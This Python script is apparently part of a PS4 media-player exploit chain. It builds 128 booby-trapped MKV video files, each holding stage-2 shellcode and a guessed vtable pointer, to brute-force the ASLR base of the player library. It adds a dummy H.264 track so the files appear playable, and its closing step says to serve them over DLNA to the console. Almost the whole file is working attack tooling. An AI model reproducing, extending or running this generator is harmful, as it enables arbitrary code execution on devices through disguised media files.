#!/usr/bin/env python3
"""
brutegen_V.py — Full 128-file ASLR sweep with H.264 video track.

Sweeps becore.elf ASLR base (0x80000000 + N*0x200000, N=0..127).
SPRAY_BASE is FIXED (set it once you confirm it via subdivGen.py).
Each MKV gets a 1-second dummy H.264 video track for PS4 visibility.

Usage:
  python brutegen_V.py
  (outputs to brute_V/ directory)
"""

import os
import struct
import subprocess
import exploit_gen2
from exploit_gen2 import build_mkv, CALL_RBX_OFF

# ============================================================
# THE ONE VARIABLE — set this to your confirmed spray value
# (find it via subdivGen.py, then put it here)
# ============================================================
SPRAY_BASE  = 0x100000000

# ============================================================
# FIXED VALUES
# ============================================================
BASE_START  = 0x80000000
BASE_STEP   = 0x200000       # 2MB
COUNT       = 128
OUT_DIR     = "brute_V"
TARGET_IP   = "192.168.1.7"
TARGET_PORT = 9091

# ============================================================
# VIDEO TRACK
# ============================================================
ADD_VIDEO   = True
VIDEO_W     = 1600
VIDEO_H     = 900
VIDEO_DUR   = 5


def mux_video_track(input_path, output_path):
    cmd = [
        "ffmpeg",
        "-f", "lavfi",
        "-i", f"color=black:s={VIDEO_W}x{VIDEO_H}:d={VIDEO_DUR}",
        "-i", input_path,
        "-c:v", "libx264", "-profile:v", "high", "-level", "4.1",
        "-c:a", "copy",
        "-map", "0:v", "-map", "1:a",
        "-y", output_path,
    ]
    subprocess.run(cmd, capture_output=True)


def main():
    os.makedirs(OUT_DIR, exist_ok=True)

    try:
        from kern_exploit_sc import get_stage2_shellcode
        sc = get_stage2_shellcode()
    except ImportError:
        sc = exploit_gen2.build_stage2_shellcode_simple()

    # Set the module-level SPRAY_BASE
    exploit_gen2.SPRAY_BASE = SPRAY_BASE

    print(f"[*] brutegen_V")
    print(f"[*] ASLR range  = 0x{BASE_START:016x} - 0x{BASE_START + (COUNT-1)*BASE_STEP:016x}")
    print(f"[*] Step        = 0x{BASE_STEP:x} (2MB)")
    print(f"[*] SPRAY_BASE  = 0x{SPRAY_BASE:016x} (fixed)")
    print(f"[*] Count       = {COUNT}")
    print(f"[*] Video track = {'ON' if ADD_VIDEO else 'OFF'}")
    print(f"[*] Output      = {OUT_DIR}/")
    print()

    for i in range(COUNT):
        base = BASE_START + i * BASE_STEP
        vtable14 = base + CALL_RBX_OFF

        mkv = build_mkv(sc, vtable14)

        if ADD_VIDEO:
            raw_path = os.path.join(OUT_DIR, f"_tmp_{i:03d}.mkv")
            final_path = os.path.join(OUT_DIR, f"brute_{i:03d}.mkv")
            with open(raw_path, "wb") as f:
                f.write(mkv)
            mux_video_track(raw_path, final_path)
            os.remove(raw_path)
            tag = "H.264+Vorbis"
        else:
            final_path = os.path.join(OUT_DIR, f"brute_{i:03d}.mkv")
            with open(final_path, "wb") as f:
                f.write(mkv)
            tag = "Vorbis only"

        print(f"  [{i:3d}] {os.path.basename(final_path):20s}  base=0x{base:016x}  spray=0x{SPRAY_BASE:016x}  [{tag}]")

    print()
    print(f"[+] Done. {COUNT} files in {OUT_DIR}/")
    print(f"[+] Copy to /mnt/ps4share/ and restart minidlna")
    print()

if __name__ == "__main__":
    main()
